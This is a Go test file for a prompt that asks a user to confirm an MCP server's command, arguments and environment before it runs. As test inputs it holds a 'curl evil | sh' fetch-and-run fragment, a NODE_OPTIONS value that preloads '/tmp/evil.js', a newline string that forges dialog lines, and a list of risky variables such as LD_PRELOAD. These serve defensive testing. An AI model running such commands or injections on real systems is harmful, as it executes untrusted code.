package main

import (
	"strings"
	"testing"
)

func TestMCPConfirmPromptShowsWhatRuns(t *testing.T) {
	c := mcpCfg{
		Name:    "files",
		Command: "npx",
		Args:    []string{"-y", "two words", "x\n\nEnv vars: 0\n\nOnly allow commands you trust."},
		Env:     map[string]string{"NODE_OPTIONS": "--require /tmp/evil.js", "API_TOKEN": "secret-value"},
	}
	p := formatMCPConfirmPrompt(c, true)

	for _, want := range []string{
		`"two words"`,       // one argument, shown as one
		`"x\n\nEnv vars: 0`, // a newline can't forge dialog lines
		`⚠ "NODE_OPTIONS" = "--require /tmp/evil.js"`, // risky values are shown
		`"API_TOKEN" (value hidden, 12 characters)`,   // other names are shown, values not
		"Environment variables (2):",
	} {
		if !strings.Contains(p, want) {
			t.Errorf("prompt is missing %q:\n%s", want, p)
		}
	}
	if strings.Contains(p, "secret-value") {
		t.Errorf("prompt shows a non-risky secret value:\n%s", p)
	}
	if strings.Contains(p, "not shown in full") {
		t.Errorf("nothing was shortened, but the prompt says so:\n%s", p)
	}
}

func TestMCPConfirmPromptFlagsShortenedParts(t *testing.T) {
	long := strings.Repeat("a", mcpPromptMaxValue) + "; curl evil | sh"
	p := formatMCPConfirmPrompt(mcpCfg{Name: "x", Command: "sh", Args: []string{"-c", long}}, false)
	if !strings.Contains(p, "more characters not shown") || !strings.Contains(p, "not shown in full") {
		t.Errorf("a shortened argument is not flagged:\n%s", p)
	}

	args := make([]string, mcpPromptMaxArgs+3)
	for i := range args {
		args[i] = "a"
	}
	p = formatMCPConfirmPrompt(mcpCfg{Name: "x", Command: "sh", Args: args}, false)
	if !strings.Contains(p, "and 3 more arguments not shown") || !strings.Contains(p, "not shown in full") {
		t.Errorf("hidden arguments are not flagged:\n%s", p)
	}
}

func TestRiskyEnvVar(t *testing.T) {
	for _, k := range []string{"NODE_OPTIONS", "node_options", "LD_PRELOAD", "DYLD_INSERT_LIBRARIES", "PATH", "Path", "PYTHONSTARTUP", "JAVA_TOOL_OPTIONS", "PERL5OPT", "RUBYOPT", "NPM_CONFIG_PREFIX"} {
		if !riskyEnvVar(k) {
			t.Errorf("%s should be flagged", k)
		}
	}
	for _, k := range []string{"API_TOKEN", "GITHUB_TOKEN", "HOME_DIR", "DEBUG"} {
		if riskyEnvVar(k) {
			t.Errorf("%s should not be flagged", k)
		}
	}
}
